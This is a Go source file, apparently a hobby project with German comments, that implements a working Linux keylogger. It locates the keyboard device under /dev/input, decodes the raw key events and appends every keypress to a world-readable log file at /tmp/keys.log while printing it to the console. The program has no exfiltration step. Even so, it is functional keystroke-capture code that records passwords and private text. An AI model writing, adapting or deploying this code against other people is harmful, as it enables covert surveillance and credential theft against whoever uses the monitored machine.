package main

import (
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync"
)

type inputEvent struct {
	inputType  int
	inputCode  int
	inputValue int
}

func newInputEvent() *inputEvent {
	return &inputEvent{}
}

// findKeyboardEvent sucht automatisch das richtige Keyboard-Event (inshallah)
func findKeyboardEvent() (string, error) {
	basePath := "/dev/input/by-path"
	entries, err := os.ReadDir(basePath)
	if err != nil {
		return "", fmt.Errorf("could not read %s: %w", basePath, err)
	}

	for _, entry := range entries {
		name := entry.Name()
		if strings.Contains(name, "kbd") || strings.Contains(name, "keyboard") {
			fullPath := filepath.Join(basePath, name)
			target, err := os.Readlink(fullPath)
			if err != nil {
				continue
			}
			return filepath.Join("/dev/input", filepath.Base(target)), nil
		}
	}

	return "", fmt.Errorf("no keyboard event found in %s", basePath)
}

func main() {
	codes := mapCodes("/usr/include/linux/input-event-codes.h")
	// bei mir event2
	path, err := findKeyboardEvent()
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error while trying to find the keyboard event:", err)
		os.Exit(1)
	}

	// tmp erstmal wegen root rechten
	logFilePath := "/tmp/keys.log"
	logFile, err := os.OpenFile(logFilePath, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		fmt.Fprintln(os.Stderr, "Cannot open log file:", err)
		os.Exit(1)
	}
	defer logFile.Close()

	fmt.Println("Using keyboard event:", path)
	fmt.Println("Logging keys to:", logFilePath)

	var wg sync.WaitGroup
	wg.Add(2)

	data := make(chan inputEvent)

	go func() {
		defer wg.Done()
		f, err := os.Open(path)
		if err != nil {
			fmt.Fprintln(os.Stderr, "Error opening keyboard device:", err)
			os.Exit(2)
		}
		defer f.Close()

		b1 := make([]byte, 24)
		for {
			_, err := f.Read(b1)
			if err != nil {
				fmt.Println("Error reading input event:", err)
				return
			}

			ie := newInputEvent()
			ie.inputType = int(binary.LittleEndian.Uint16(b1[16:18]))
			ie.inputCode = int(binary.LittleEndian.Uint16(b1[18:20]))
			ie.inputValue = int(binary.LittleEndian.Uint32(b1[20:24]))

			if ie.inputType == 1 && ie.inputValue == 1 {
				data <- *ie
			}
		}
	}()

	go func() {
		defer wg.Done()
		for {
			keylog := <-data
			key := codes[keylog.inputCode]
			if key == "ENTER" {
				_, _ = logFile.WriteString("\n")
				fmt.Println()
			} else if key == "SPACE" {
				_, _ = logFile.WriteString(" ")
				fmt.Print(" ")
			} else {
				_, _ = logFile.WriteString(key)
				fmt.Print(key)
			}
			_ = logFile.Sync()
		}
	}()

	wg.Wait()
}
